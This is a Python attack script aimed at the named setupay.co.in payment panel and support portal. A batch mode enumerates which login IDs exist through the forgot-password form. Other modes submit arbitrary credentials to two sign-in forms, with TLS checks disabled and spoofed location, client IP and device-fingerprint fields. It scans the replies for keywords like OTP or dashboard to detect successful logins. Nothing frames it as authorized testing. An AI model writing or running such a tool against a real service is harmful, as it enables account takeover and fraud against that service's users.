import requests,re,sys,json
requests.packages.urllib3.disable_warnings()
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
FP="https://panel.setupay.co.in/ForgotPassword"
SIGN="https://panel.setupay.co.in/SignIn"
SUP="https://support.setupay.co.in/"

def sess():
    s=requests.Session()
    s.headers.update({"User-Agent":UA,"Accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8","Accept-Language":"en-US,en;q=0.9"})
    return s

def fld(h,n):
    m=re.search("name=\""+re.escape(n)+"\"[^>]*?value=\"([^\"]*)\"",h)
    return m.group(1) if m else ""

def txt(h):
    h=re.sub(r"<script.*?</script>"," ",h,flags=re.S|re.I)
    h=re.sub(r"<style.*?</style>"," ",h,flags=re.S|re.I)
    t=re.sub(r"<[^>]+>"," ",h)
    t=re.sub(r"\s+"," ",t)
    return t.strip()

def report(tag,r,quiet=False):
    t=r.text
    body=txt(t)
    flags=[]
    for k in ["not found","no account","invalid","does not exist","locked","attempt","security question","verify pan","pan","otp","step 02","step 2","create password","security answer","welcome","dashboard","logout","sign out","incorrect","captcha"]:
        if k in body.lower(): flags.append(k)
    if quiet:
        print("RES "+tag+" st="+str(r.status_code)+" len="+str(len(t))+" flags="+json.dumps(flags))
        return
    print("#### "+tag)
    print("STATUS="+str(r.status_code)+" LEN="+str(len(t))+" URL="+r.url)
    print("FLAGS="+json.dumps(flags))
    print("BODY="+body[-1200:])
    print()

def fp(login,quiet=False):
    s=sess(); h=s.get(FP,verify=False,timeout=25).text
    data={"__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__VIEWSTATEENCRYPTED":fld(h,"__VIEWSTATEENCRYPTED"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"hdnToken":fld(h,"hdnToken"),"txtLogin":login,"btnFind":"Continue"}
    r=s.post(FP,data=data,verify=False,timeout=25)
    if quiet:
        body=txt(r.text)
        found = "could not find that login id" not in body.lower()
        extra=""
        if found:
            q=re.search(r"(Step 02.{0,200})",body)
            extra=" SNIP="+(q.group(0) if q else body[-500:])
        print("FPCHECK login="+login+" found="+str(found)+" st="+str(r.status_code)+" len="+str(len(r.text))+extra)
    else:
        report("FP login="+login,r)

def sup(u,p):
    s=sess(); h=s.get(SUP,verify=False,timeout=25).text
    data={"__EVENTTARGET":"btnLogin","__EVENTARGUMENT":"","__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"__EVENTVALIDATION":fld(h,"__EVENTVALIDATION"),"txtloginid":u,"txtpassword":p,"spRemember":"on","btnLogin":"Sign In","hdnLatitude":"28.6139","hdnLongitude":"77.2090","hdnAccuracy":"10","hdnGeoStatus":"granted","hdnDeviceInfo":UA,"hdnTimeZone":"Asia/Kolkata","hdnScreen":"1920x1080"}
    r=s.post(SUP,data=data,verify=False,timeout=25)
    report("SUP user="+u+" pass="+p,r)

def pan(u,p):
    s=sess(); h=s.get(SIGN,verify=False,timeout=25).text
    data={"__VIEWSTATE":fld(h,"__VIEWSTATE"),"__VIEWSTATEGENERATOR":fld(h,"__VIEWSTATEGENERATOR"),"UserID":u,"password":p,"loginMode":"OTP","htypes":"","hClientIp":"103.171.45.179","hDeviceFingerprint":"fp-9f2a1c","hLatitude":"28.6139","hLongitude":"77.2090","hGeoAccuracy":"10","hGeoReq":"1"}
    r=s.post(SIGN,data=data,verify=False,timeout=25)
    report("PAN user="+u+" pass="+p,r)

if __name__=="__main__":
    a=sys.argv[1]
    if a=="fp": fp(sys.argv[2])
    elif a=="fpbatch":
        for u in sys.argv[2:]: fp(u,True)
    elif a=="sup": sup(sys.argv[2],sys.argv[3])
    elif a=="pan": pan(sys.argv[2],sys.argv[3])
